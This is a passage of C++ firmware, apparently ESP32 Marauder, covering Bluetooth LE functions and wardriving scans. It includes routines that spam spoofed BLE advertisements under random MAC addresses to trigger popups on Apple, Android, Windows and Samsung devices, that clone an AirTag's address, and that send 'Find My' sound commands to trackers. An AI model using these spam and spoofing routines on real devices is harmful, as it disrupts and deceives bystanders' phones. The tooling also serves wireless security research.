      if (send_success) {
        #ifdef HAS_SCREEN
        if (gui) {
          display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
          display_obj.tft.println("Command sent");
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        }
        #endif
      } else {
        #ifdef HAS_SCREEN
        if (gui) {
          display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
          display_obj.tft.println("Failed to send FMNA cmd");
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        }
        #endif
      }
    }
    else {
      #ifdef HAS_SCREEN
      if (gui)
        display_obj.tft.println("Type: DULT");
      #endif
      send_success = this->sendDultSoundCommand(nimbleClient);
      if (send_success) {
        #ifdef HAS_SCREEN
        if (gui) {
          display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
          display_obj.tft.println("Command sent");
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        }
        #endif
      } else {
        #ifdef HAS_SCREEN
        if (gui) {
          display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
          display_obj.tft.println("Failed to send DULT cmd");
          display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        }
        #endif
      }
    }
  } else if (device_type == -2) {
    #ifdef HAS_SCREEN
    if (gui) {
      display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
      display_obj.tft.println("Failed to init client");
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    #endif
  } else if (device_type == -3) {
    #ifdef HAS_SCREEN
    if (gui) {
      display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
      display_obj.tft.println("No target services");
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    #endif
  } else {
    #ifdef HAS_SCREEN
    if (gui) {
      display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
      display_obj.tft.println("Failed to connect");
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    #endif
  }

  this->releaseNimbleClient();
  NimBLEDevice::deinit(true);

  return send_success;
}

bool WiFiScan::executeFindMySound(bool gui) {
  bool send_success = false;
  bool selected = false;

  #ifdef HAS_SCREEN
  if (gui) {
    display_obj.clearScreen();
    display_obj.tft.setCursor(0, (TFT_HEIGHT / 4));
    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    display_obj.tft.println("Sending sound command...\n");
  }
  #endif

  for (int i = 0; i < airtags->size(); i++) {

    AirTag airtag = airtags->get(i);

    if (airtag.selected) {
      #ifdef HAS_SCREEN
      if (gui)
        display_obj.tft.println("Targeting " + screenMac(airtag.mac));
      #endif

      selected = true;

      if (!this->backendFindMySound(airtag.device_address, gui)) {
        airtag.connectable = false;
        airtags->set(i, airtag);
      }

      break;
    }
  }

  return send_success;
}

void WiFiScan::executeFindMyLive(uint32_t current_time) {
  if (connectionPending && !operationInProgress) {
    this->shutdownBLE();
    operationInProgress = true;
    connectionPending = false;

    NimBLEAddress address = pendingAddress;

    this->setLEDMode(MODE_ATTACK);

    this->backendFindMySound(address);

    operationInProgress = false;

    this->initializeFindMyScan();
  }

  if (!connectionPending && !operationInProgress && !this->ble_initialized)
    this->initializeFindMyScan();
}

void WiFiScan::initializeFindMyScan() {
  NimBLEDevice::init("");
  pBLEScan = NimBLEDevice::getScan();

  #ifndef HAS_NIMBLE_2
    pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, true);
  #else
    pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, true);
  #endif

  pBLEScan->setActiveScan(true); //active scan uses more power, but get results faster
  pBLEScan->setInterval(50);
  pBLEScan->setWindow(30);  // less or equal setInterval value
  pBLEScan->setMaxResults(0);
  pBLEScan->setDuplicateFilter(false);
  pBLEScan->start(0, scanCompleteCB, false);
  this->setLEDMode(MODE_SNIFF);
  this->ble_initialized = true;
  Serial.println("Initialized NimBLEDevice scan");
}
#endif

void WiFiScan::executeBLESpam(EBLEPayloadType type) {
  #ifdef HAS_BT
    uint32_t now_time = millis();
    uint8_t macAddr[6];
    generateRandomMac(macAddr);

    if (type == Apple2) {
      this->setBaseMacAddress(macAddr);
      NimBLEDevice::init("");
      #ifdef HAS_NIMBLE_2
        if (!NimBLEDevice::setPower(20))
          Serial.println("Failed to set NimBLE output power");
      #endif
      NimBLEServer *pServer = NimBLEDevice::createServer();

      pAdvertising = pServer->getAdvertising();

      delay(10);

      NimBLEAdvertisementData advertisementData = this->GetUniversalAdvertisementData(Apple);
      pAdvertising->setAdvertisementData(advertisementData);

      #ifdef HAS_NIMBLE_2
        pAdvertising->setConnectableMode((random(2) == 0) ? BLE_GAP_CONN_MODE_NON : BLE_GAP_CONN_MODE_UND);
        pAdvertising->setDiscoverableMode(random(3));
        pAdvertising->setMinInterval(0x20);
        pAdvertising->setMaxInterval(0x20);
        pAdvertising->setPreferredParams(0x20, 0x20);
      #else
        pAdvertising->setMaxInterval(0x20);
        pAdvertising->setMinInterval(0x20);
        pAdvertising->setMinPreferred(0x20);
        pAdvertising->setMaxPreferred(0x20);
      #endif

      pAdvertising->start();
      delay(500);
      pAdvertising->stop();

      delay(10);

      NimBLEDevice::deinit();
    }
    else if (type == Apple) {
      if ((now_time - this->last_sour_apple_update > 1000) || (this->last_sour_apple_update == 0) || (!this->ble_initialized)) {
        this->setBaseMacAddress(macAddr);

        NimBLEDevice::init("");
        #ifdef HAS_NIMBLE_2
          if (!NimBLEDevice::setPower(20))
            Serial.println("Failed to set NimBLE output power");
        #endif
        NimBLEServer *pServer = NimBLEDevice::createServer();

        pAdvertising = pServer->getAdvertising();

        delay(40);

        NimBLEAdvertisementData advertisementData = this->GetUniversalAdvertisementData(Apple);
        pAdvertising->setAdvertisementData(advertisementData);

        this->ble_initialized = true;
      }

      pAdvertising->start();
      delay(60);
      pAdvertising->stop();

      if ((now_time - this->last_sour_apple_update > 1000) || (this->last_sour_apple_update == 0)) {
        this->last_sour_apple_update = now_time;
        NimBLEDevice::deinit();
        this->ble_initialized = false;
      }
    }
    else if (type == Airtag) {
      for (int i = 0; i < airtags->size(); i++) {
        AirTag airtag = airtags->get(i);
        if (airtag.selected) {
          convertMacStringToUint8(airtag.mac, macAddr);

          macAddr[5] -= 2;

          // Do this because ESP32 BT addr is Base MAC + 2
          
          this->setBaseMacAddress(macAddr);

          NimBLEDevice::init("");

          #ifdef HAS_NIMBLE_2
            if (!NimBLEDevice::setPower(20))
              Serial.println("Failed to set NimBLE output power");
          #endif

          NimBLEServer *pServer = NimBLEDevice::createServer();

          pAdvertising = pServer->getAdvertising();

          //NimBLEAdvertisementData advertisementData = getSwiftAdvertisementData();
          NimBLEAdvertisementData advertisementData = this->GetUniversalAdvertisementData(Airtag);
          pAdvertising->setAdvertisementData(advertisementData);
          pAdvertising->start();
          delay(10);
          pAdvertising->stop();

          //#ifndef HAS_DUAL_BAND
            NimBLEDevice::deinit();
          //#endif

          break;
        }
      }
    }
    else if ((type == Microsoft) ||
             (type == Google) ||
             (type == Samsung) ||
             (type == FlipperZero)) {
      this->setBaseMacAddress(macAddr);

      NimBLEDevice::init("");

      #ifdef HAS_NIMBLE_2
        if (!NimBLEDevice::setPower(20))
          Serial.println("Failed to set NimBLE output power");
      #endif

      NimBLEServer *pServer = NimBLEDevice::createServer();

      pAdvertising = pServer->getAdvertising();

      NimBLEAdvertisementData advertisementData = this->GetUniversalAdvertisementData(type);
      pAdvertising->setAdvertisementData(advertisementData);
      pAdvertising->start();
      delay(10);
      pAdvertising->stop();

      NimBLEDevice::deinit();
    }
  #endif
}

/*void WiFiScan::executeAppleJuice() { // Slower version of Sour Apple, pop up device easier
  #ifdef HAS_BT
    uint8_t macAddr[6];
    generateRandomMac(macAddr);
    this->setBaseMacAddress(macAddr);
    NimBLEDevice::init("");
    NimBLEServer *pServer = NimBLEDevice::createServer();

    pAdvertising = pServer->getAdvertising();

    delay(10);

    NimBLEAdvertisementData advertisementData = this->GetUniversalAdvertisementData(Apple);
    pAdvertising->setAdvertisementData(advertisementData);

    #ifdef HAS_NIMBLE_2
      pAdvertising->setConnectableMode((random(2) == 0) ? BLE_GAP_CONN_MODE_NON : BLE_GAP_CONN_MODE_UND);
      pAdvertising->setDiscoverableMode(random(3));
      pAdvertising->setMinInterval(0x20);
      pAdvertising->setMaxInterval(0x20);
      pAdvertising->setPreferredParams(0x20, 0x20);
    #else
      pAdvertising->setMaxInterval(0x20);
      pAdvertising->setMinInterval(0x20);
      pAdvertising->setMinPreferred(0x20);
      pAdvertising->setMaxPreferred(0x20);
    #endif

    pAdvertising->start();
    delay(500);
    pAdvertising->stop();

    delay(10);

    NimBLEDevice::deinit();

  #endif
}*/

/*void WiFiScan::executeSourApple() {
  uint32_t now_time = millis();
  #ifdef HAS_BT
    if ((now_time - this->last_sour_apple_update > 1000) || (this->last_sour_apple_update == 0) || (!this->ble_initialized)) {
      uint8_t macAddr[6];
      generateRandomMac(macAddr);
      this->setBaseMacAddress(macAddr);

      NimBLEDevice::init("");
      NimBLEServer *pServer = NimBLEDevice::createServer();

      pAdvertising = pServer->getAdvertising();

      delay(40);

      NimBLEAdvertisementData advertisementData = this->GetUniversalAdvertisementData(Apple);
      pAdvertising->setAdvertisementData(advertisementData);

      this->ble_initialized = true;
    }

    pAdvertising->start();
    delay(60);
    pAdvertising->stop();

    if ((now_time - this->last_sour_apple_update > 1000) || (this->last_sour_apple_update == 0)) {
      this->last_sour_apple_update = now_time;
      NimBLEDevice::deinit();
      this->ble_initialized = false;
    }

  #endif
}*/

void WiFiScan::setBaseMacAddress(uint8_t macAddr[6]) {
  // Use ESP-IDF function to set the base MAC address
  //#ifndef HAS_DUAL_BAND
    esp_err_t err = esp_base_mac_addr_set(macAddr);

    // Check for success or handle errors
    //if (err == ESP_OK) {
    //  return;
    //} 
    //else if (err == ESP_ERR_INVALID_ARG) {
    //  Serial.println(F("Error: Invalid MAC address argument."));
    //} 
    //else {
    //  Serial.printf("Error: Failed to set MAC address. Code: %d\n", err);
    //}
  //#endif
}

/*void WiFiScan::executeWarDrive() {
  #ifdef HAS_GPS
    if (gps_obj.getGpsModuleStatus()) {
      bool do_save;
      String display_string;

      if (currentScanMode == WIFI_SCAN_WAR_DRIVE) {
        #ifdef HAS_BT
          if (pBLEScan->isScanning()) {
            this->ble_scanning = true;
            return;
          }
          else
            this->ble_scanning = false;
        #endif
      }

      int scan_status = WiFi.scanComplete();

      if (scan_status == WIFI_SCAN_RUNNING) {
        delay(1);
        return;
      }
      else if (scan_status == WIFI_SCAN_FAILED) {
        this->wifi_initialized = true;
        this->shutdownWiFi();
        this->startWardriverWiFi();
        this->wifi_initialized = true;
        delay(100);
      }
      
      bool do_continue = false;

      if (scan_status > 0) {
        for (int i = 0; i < scan_status; i++) {
          do_continue = true;
          do_save = gps_obj.getFixStatus();
          uint8_t *this_bssid_raw = WiFi.BSSID(i);
          char this_bssid[18] = {0};
          sprintf(this_bssid, "%02X:%02X:%02X:%02X:%02X:%02X", this_bssid_raw[0], this_bssid_raw[1], this_bssid_raw[2], this_bssid_raw[3], this_bssid_raw[4], this_bssid_raw[5]);

          if (this->seen_mac(this_bssid_raw))
            continue;

          this->save_mac(this_bssid_raw);

          String ssid = WiFi.SSID(i);

          ssid.replace(",","_");

          const uint16_t channel = WiFi.channel(i);
          String wardrive_line = WiFi.BSSIDstr(i) + "," + ssid + "," + this->security_int_to_string(WiFi.encryptionType(i)) + "," + gps_obj.getDatetime() + "," + (String)channel + "," + (String)wigleFrequencyMHz(channel) + "," + (String)WiFi.RSSI(i) + "," + gps_obj.getLat() + "," + gps_obj.getLon() + "," + gps_obj.getAlt() + "," + gps_obj.getAccuracy() + ",,0,WIFI\n";
          Serial.print((String)this->mac_history_cursor + " | " + wardrive_line);

          if (do_save) {
            buffer_obj.append(wardrive_line);
          }

          this->beacon_frames++;
        }

        // Free up that memory, you sexy devil
        WiFi.scanDelete();

        // Detect some probes for a little bit
        this->wifi_initialized = true;
        this->shutdownWiFi();
        esp_wifi_init(&cfg2);
        #ifdef HAS_IDF_3
          esp_wifi_set_country(&country);
          esp_event_loop_create_default();
        #endif
        this->setWiFiMode(WIFI_MODE_AP, beaconSnifferCallback);
        this->changeChannel(1);

        // WiFi has completed scan.
        // Start a BLE scan
        if (currentScanMode == WIFI_SCAN_WAR_DRIVE) {
          #ifdef HAS_BT
            this->bt_pending_clear = true;
            while (bt_cb_busy)
              delay(100);
            pBLEScan->clearResults();
            #ifdef HAS_NIMBLE_2
              pBLEScan->start(500, false, false); // Scan is in MS
            #else
              pBLEScan->start(1, scanCompleteCB, false); // Scan is in Seconds
            #endif
            this->ble_scanning = true;
            this->bt_pending_clear = false;
          #endif
        }
      }

      if (!this->ble_scanning)
        this->wifi_initialized = true;
        this->shutdownWiFi();
        this->startWardriverWiFi();
        WiFi.scanNetworks(true, true, false, 80);
    }
  #endif
}*/

void WiFiScan::executeWarDrive() {
  #ifdef HAS_GPS
    if (gps_obj.getGpsModuleStatus()) {
      if (this->updateGeofenceState()) {
        WiFi.scanDelete();
        #ifdef HAS_BT
          if (pBLEScan && pBLEScan->isScanning()) pBLEScan->stop();
          this->ble_scanning = false;
        #endif
        delay(10);
        return;
      }
      bool do_save;
      String display_string;

      // Reversed
      // Weighted US-focused wardriving channel schedule.
      // 2.4 GHz: 1, 6, 11 prioritized.
      // 5 GHz: common non-DFS lower/upper UNII channels prioritized.
      #ifdef HAS_DUAL_BAND
      static const uint8_t wardrive_channels[] = {
        161, 157, 153, 149,
        48, 44, 40, 36,
        11, 6, 1,
        161, 157, 153, 149,
        48, 44, 40, 36,
        11, 6, 1,

        177, 173, 169, 165, 161, 157, 153, 149,
        144, 140, 136, 132, 128, 124, 120, 116, 112, 100,
        64, 60, 56, 52,
        48, 44, 40, 36,

        // Full 2.4 GHz pass (reversed)
        14, 13, 12, 11, 10, 9, 8, 7, 6, 5, 4, 3, 2, 1
      };
      #else
      static const uint8_t wardrive_channels[] = {
        11, 6, 1,
        11, 6, 1,

        // Full 2.4 GHz pass (reversed)
        14, 13, 12, 11, 10, 9, 8, 7, 6, 5, 4, 3, 2, 1
      };
      #endif

      //static uint8_t wardrive_channel_index = 0;

      const uint8_t wardrive_channel_count = sizeof(wardrive_channels) / sizeof(wardrive_channels[0]);

      if (currentScanMode == WIFI_SCAN_WAR_DRIVE) {
        #ifdef HAS_BT
          if (pBLEScan->isScanning()) {
            this->ble_scanning = true;
            return;
          }
          else {
            this->ble_scanning = false;
          }
        #endif
      }

      int scan_status = WiFi.scanComplete();

      if (scan_status == WIFI_SCAN_RUNNING) {
        delay(1);
        return;
      }
      else if (scan_status == WIFI_SCAN_FAILED) {
        this->wifi_initialized = true;
        this->shutdownWiFi();
        this->startWardriverWiFi();
        this->wifi_initialized = true;
        delay(100);
      }

      bool wifi_scan_done = (scan_status >= 0);

      if (scan_status >= 0) {
        for (int i = 0; i < scan_status; i++) {
          do_save = gps_obj.getFixStatus();

          uint8_t *this_bssid_raw = WiFi.BSSID(i);
          char this_bssid[18] = {0};

          sprintf(
            this_bssid,
            "%02X:%02X:%02X:%02X:%02X:%02X",
            this_bssid_raw[0],
            this_bssid_raw[1],
            this_bssid_raw[2],
            this_bssid_raw[3],
            this_bssid_raw[4],
            this_bssid_raw[5]
          );

          if (this->seen_mac(this_bssid_raw))
            continue;

          this->save_mac(this_bssid_raw);

          String ssid = WiFi.SSID(i);
          ssid.replace(",", "_");

          const uint16_t channel = WiFi.channel(i);
          String wardrive_line =
            WiFi.BSSIDstr(i) + "," +
            ssid + "," +
            this->security_int_to_string(WiFi.encryptionType(i)) + "," +
            gps_obj.getDatetime() + "," +
            (String)channel + "," +
            (String)wigleFrequencyMHz(channel) + "," +
            (String)WiFi.RSSI(i) + "," +
            gps_obj.getLat() + "," +
            gps_obj.getLon() + "," +
            gps_obj.getAlt() + "," +
            gps_obj.getAccuracy() + ",,0,WIFI\n";

          Serial.print((String)this->mac_history_cursor + " | " + wardrive_line);

          if (do_save) {
            buffer_obj.append(wardrive_line);
          }

          this->beacon_frames++;
        }

        WiFi.scanDelete();

        // Detect some probes for a little bit
        if ((this->wardrive_channel_index + 1) % 4 == 0) {
          this->wifi_initialized = true;
          this->shutdownWiFi();
          esp_err_t init_err = esp_wifi_init(&cfg2);
          if (init_err != ESP_OK) {
            Serial.print(F("Wardrive probe WiFi init failed: err=0x"));
            Serial.println(init_err, HEX);
            this->startWardriverWiFi();
            this->wifi_initialized = true;
            delay(100);
            return;
          }
          this->wifi_initialized = true;
          #ifdef HAS_IDF_3
            esp_wifi_set_country(&country);
            esp_event_loop_create_default();
          #endif
          this->setWiFiMode(WIFI_MODE_AP, beaconSnifferCallback);
          if (!this->throwThatShitInACircle()) {
            this->shutdownWiFi();
            this->startWardriverWiFi();
            this->wifi_initialized = true;
            delay(100);
            return;
          }
          this->changeChannel(1);
        }

        // Only run BLE after the entire weighted WiFi channel list has completed.
        //if (currentScanMode == WIFI_SCAN_WAR_DRIVE && this->wardrive_channel_index >= wardrive_channel_count) {
        if (currentScanMode == WIFI_SCAN_WAR_DRIVE && this->wardrive_channel_index % 4 == 0) {
          #ifdef HAS_BT
            this->bt_pending_clear = true;

            while (bt_cb_busy)
              delay(100);

            pBLEScan->clearResults();

            #ifdef HAS_NIMBLE_2
              pBLEScan->start(500, false, false);
            #else
              pBLEScan->start(1, scanCompleteCB, false);
            #endif

            this->ble_scanning = true;
            this->bt_pending_clear = false;
          #endif
        }
      }

      if (!this->ble_scanning) {
        // BLE just finished, or WiFi channel cycle completed without BLE support.
        // Start the next WiFi channel cycle.
        if (this->wardrive_channel_index >= wardrive_channel_count)
          this->wardrive_channel_index = 0;

        uint8_t scan_channel = wardrive_channels[this->wardrive_channel_index];
        this->wardrive_channel_index++;

        #ifdef HAS_DUAL_BAND
          WiFi.scanNetworks(true, true, false, 80, scan_channel);
        #else
          WiFi.scanNetworks(true, true, false, 125, scan_channel);
        #endif
      }
    }
  #endif
}

void WiFiScan::reloadGeofences() {
  for (uint8_t i = 0; i < MAX_GEOFENCES; i++)
    settings_obj.loadGeofence(i, this->geofences[i]);
  this->last_geofence_check = 0;
}

bool WiFiScan::updateGeofenceState(bool force) {
  #ifdef HAS_GPS
    const uint32_t now = millis();
    if (!force && this->last_geofence_check && now - this->last_geofence_check < 500)
      return this->geofence_paused;
    this->last_geofence_check = now;

    bool inside = false;
    String matched = "";
    if (gps_obj.getFixStatus()) {
      const double lat = gps_obj.getLat().toDouble();
      const double lon = gps_obj.getLon().toDouble();
      for (uint8_t i = 0; i < MAX_GEOFENCES; i++) {
        const GeofenceConfig& fence = this->geofences[i];
        if (fence.enabled && GeofenceMath::distanceMiles(lat, lon, fence.latitude, fence.longitude) <= fence.radiusMiles) {
          inside = true;
          matched = fence.name;
          break;
        }
      }
    }

    if (inside != this->geofence_paused || (inside && matched != this->active_geofence_name)) {
      this->geofence_paused = inside;
      this->active_geofence_name = matched;
      if (inside) {
        Serial.println("Wardrive paused inside geofence: " + matched);
      } else {
        Serial.println(F("Wardrive resumed outside geofence"));
      }
      this->renderWardriveGeofenceState();
    }
  #endif
  return this->geofence_paused;
}

void WiFiScan::renderWardriveGeofenceState() {
  #ifdef HAS_SCREEN
    // Rebuild the normal wardrive chrome on both entry and exit so no font,
    // text-size, or stale pixels leak between the overlay and scan UI.
    this->setupScanDisplayArea(TFT_WHITE, TFT_GREEN);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0, 16, SCREEN_WIDTH, 16, TFT_GREEN);
      display_obj.tft.drawCentreString("Wardrive", SCREEN_WIDTH / 2, 16, 2);
    #endif
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    this->drawWardriveGeofenceBadge();
  #endif
}

void WiFiScan::drawWardriveGeofenceBadge() {
  #ifdef HAS_SCREEN
    const int16_t badge_height = 12;
    #ifdef HAS_TOUCH
      // Keep the badge immediately above the 50 px POI touch control.
      const int16_t badge_y = (SCREEN_HEIGHT - 64 > STATUS_BAR_WIDTH * 2) ?
        SCREEN_HEIGHT - 64 : STATUS_BAR_WIDTH * 2;
    #else
      const int16_t badge_y = SCREEN_HEIGHT - badge_height;
    #endif
    String label = this->geofence_paused ? "GF: IN " + this->active_geofence_name : "GF: CLEAR";

    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setTextSize(1);
    while (label.length() > 1 && display_obj.tft.textWidth(label) > SCREEN_WIDTH - 6)
      label.remove(label.length() - 1);

    const uint16_t color = this->geofence_paused ? TFT_RED : TFT_GREEN;
    display_obj.tft.fillRect(0, badge_y, SCREEN_WIDTH, badge_height, TFT_BLACK);
    display_obj.tft.drawRect(0, badge_y, SCREEN_WIDTH, badge_height, color);
    display_obj.tft.setTextColor(color, TFT_BLACK);
    display_obj.tft.setCursor(3, badge_y + 2);
    display_obj.tft.print(label);
  #endif
}

void WiFiScan::openPoiFile() {
  #if defined(HAS_GPS) && defined(HAS_SD)
    int fileIndex = 0;
    while (SD.exists("/wardrive_poi_" + String(fileIndex) + ".gpx"))
      fileIndex++;
    poiFileName = "/wardrive_poi_" + String(fileIndex) + ".gpx";
    poiFile = SD.open(poiFileName, FILE_WRITE);
    if (poiFile) {
      poiFile.print("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<gpx version=\"1.1\" creator=\"ESP32Marauder\">\n");
      poiFile.close();
      poiFileOpen = true;
      poiCount = 0;
    } 
  #endif
}

void WiFiScan::closePoiFile() {
  #if defined(HAS_GPS) && defined(HAS_SD)
    if (poiFileOpen) {
      if (poiCount > 0) {
        poiFile = SD.open(poiFileName, FILE_APPEND);
        if (poiFile) {
          poiFile.print("</gpx>\n");
          poiFile.close();
        }
      } else {
        sd_obj.removeFile(poiFileName);
      }
      poiFileOpen = false;
      poiCount = 0;
    }
  #endif
}

void WiFiScan::tagPOI(const char* label) {
  #if defined(HAS_GPS) && defined(HAS_SD)
    if (currentScanMode != WIFI_SCAN_WAR_DRIVE && currentScanMode != WIFI_SCAN_STATION_WAR_DRIVE) {
      return;
    }
    if (!gps_obj.getFixStatus()) {
      return;
    }
    if (!poiFileOpen) {
      return;
    }
    poiCount++;
    String poiLabel;
    if (label == nullptr || strlen(label) == 0)
      poiLabel = "POI " + String(poiCount);
    else
      poiLabel = String(label);

    String datetime = gps_obj.getDatetime();
    datetime.replace(" ", "T");
    datetime += "Z";

    poiFile = SD.open(poiFileName, FILE_APPEND);
    if (poiFile) {
      poiFile.print("  <wpt lat=\"" + gps_obj.getLat() + "\" lon=\"" + gps_obj.getLon() + "\">\n");
      poiFile.print("    <ele>" + String(gps_obj.getAlt(), 2) + "</ele>\n");
      poiFile.print("    <time>" + datetime + "</time>\n");
      poiFile.print("    <name>" + poiLabel + "</name>\n");
      poiFile.print("  </wpt>\n");
      poiFile.close();
    }
    Serial.println("POI tagged: " + poiLabel + " (" + gps_obj.getLat() + ", " + gps_obj.getLon() + ")");
  #endif
}

void WiFiScan::onWiFiEvent(WiFiEvent_t event, WiFiEventInfo_t info) {
  #ifdef HAS_SCREEN
    extern WiFiScan wifi_scan_obj;

    switch (event) {
      case ARDUINO_EVENT_WIFI_AP_STACONNECTED: {
        char macStr[18];

        snprintf(macStr,
                sizeof(macStr),
                "%02X:%02X:%02X:%02X:%02X:%02X",
                info.wifi_ap_staconnected.mac[0],
                info.wifi_ap_staconnected.mac[1],
                info.wifi_ap_staconnected.mac[2],
                info.wifi_ap_staconnected.mac[3],
                info.wifi_ap_staconnected.mac[4],
                info.wifi_ap_staconnected.mac[5]);

        lastClientMAC = String(macStr);
        break;
      }

      case ARDUINO_EVENT_WIFI_AP_STAIPASSIGNED: {
        IPAddress ip(info.wifi_ap_staipassigned.ip.addr);
        lastClientIP = ip.toString();

        Serial.println("Client IP assigned" + lastClientIP);

        display_obj.tft.setTextSize(1);
        if (wifi_scan_obj.currentScanMode == WIFI_SCAN_DISPLAY_AP_INFO) {
          display_obj.tft.fillRect(0,
                              ((SCREEN_HEIGHT / 3) * 2),
                              TFT_WIDTH,
                              SCREEN_HEIGHT,
                              TFT_BLACK);
          display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
          display_obj.tft.setCursor(0, ((SCREEN_HEIGHT / 3) * 2));
          display_obj.tft.println(screenMac(lastClientMAC) + "\n" + lastClientIP + "\nconnected");
        }
        break;
      }
      case ARDUINO_EVENT_WIFI_AP_STADISCONNECTED: {
        char macStr[18];

        snprintf(macStr,
                sizeof(macStr),
                "%02X:%02X:%02X:%02X:%02X:%02X",
                info.wifi_ap_staconnected.mac[0],
                info.wifi_ap_staconnected.mac[1],
                info.wifi_ap_staconnected.mac[2],
                info.wifi_ap_staconnected.mac[3],
                info.wifi_ap_staconnected.mac[4],
                info.wifi_ap_staconnected.mac[5]);

        display_obj.tft.fillRect(0,
                              ((SCREEN_HEIGHT / 3) * 2),
                              TFT_WIDTH,
                              SCREEN_HEIGHT,
                              TFT_BLACK);
        display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
        display_obj.tft.setCursor(0, ((SCREEN_HEIGHT / 3) * 2));
        display_obj.tft.println(screenMac(String(macStr)) + "\nClient disconnected");
        break;
      }

      default:
        break;
    }
  #endif
}

void WiFiScan::displayAPStats() {
  #ifdef HAS_SCREEN
    display_obj.tft.fillRect(0,
                            (STATUS_BAR_WIDTH * 2),
                            TFT_WIDTH,
                            ((SCREEN_HEIGHT / 3) * 2) - 1 - (STATUS_BAR_WIDTH * 2),
                            TFT_BLACK);

  #ifndef HAS_MINI_SCREEN
    display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH);
    display_obj.tft.setTextSize(2);
  #else
    display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH);
    display_obj.tft.setTextSize(1);
  #endif

    display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
    display_obj.tft.println("SSID:");
    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    display_obj.tft.println(screenName(WiFi.softAPSSID()));

    display_obj.tft.println("");

    uint8_t num_clients = WiFi.softAPgetStationNum();

    if (num_clients != this->connected_devices) {
      // New device connected
      if (num_clients > this->connected_devices) {

      }
      this->connected_devices = num_clients;
    }

    display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
    display_obj.tft.print("Clients: ");
    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    display_obj.tft.println((String)num_clients);

    uint8_t primaryChannel;
    wifi_second_chan_t secondChannel;
    esp_err_t err = esp_wifi_get_channel(&primaryChannel, &secondChannel);

    display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
    display_obj.tft.print("Channel: ");
    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    display_obj.tft.println((String)primaryChannel);
  #endif
}

void WiFiScan::displayWardriveStats() {
  #ifdef HAS_SCREEN
    #ifdef HAS_GPS
      uint8_t line_count = 0;
      display_obj.tft.fillRect(0,
                              (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                              TFT_WIDTH,
                              TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                              TFT_BLACK);

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 4) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
      #else
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 3) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
      #endif

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(3);
        display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
        display_obj.tft.println("WiFi: " + (String)this->beacon_frames);
        display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
        display_obj.tft.println("BT: " + (String)this->bt_frames);
        display_obj.tft.setTextSize(2);
        display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
        display_obj.tft.println("Flock: " + (String)this->flock_devices + "\n");
      #else
        display_obj.tft.setTextSize(2);
        display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
        display_obj.tft.println("WiFi:" + (String)this->beacon_frames);
        display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
        display_obj.tft.println("BT:" + (String)this->bt_frames);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
        display_obj.tft.println("Flock: " + (String)this->flock_devices + "\n");
      #endif
      

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(2);
      #else
        display_obj.tft.setTextSize(1);
      #endif
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);

      display_obj.tft.println("Sats: " + (String)gps_obj.getNumSats() + "\n");

      display_obj.tft.setTextSize(1);

      #ifdef HAS_SD
        display_obj.tft.println("File: " + buffer_obj.getFileName());
        display_obj.tft.println("Size: " + (String)((float)sd_obj.getFile(buffer_obj.getFileName()).size() / 1024) + "KB");
      #endif

      // POI button — full width bottom bar
      #ifdef HAS_TOUCH
        display_obj.tft.drawRect(0, SCREEN_HEIGHT - 50, SCREEN_WIDTH, 50, TFT_MAGENTA);
        display_obj.tft.setTextSize(2);
        display_obj.tft.setTextColor(TFT_MAGENTA, TFT_BLACK);
        String poiText = "POI (" + String(this->poiCount) + ")";
        int16_t poiTextWidth = poiText.length() * 12; // 12px per char at size 2
        display_obj.tft.setCursor((SCREEN_WIDTH - poiTextWidth) / 2, SCREEN_HEIGHT - 33);
        display_obj.tft.print(poiText);
      #endif

      this->drawWardriveGeofenceBadge();

    #endif
  #endif
}

// Function to start running a beacon scan
void WiFiScan::RunBeaconScan(uint8_t scan_mode, uint16_t color) {
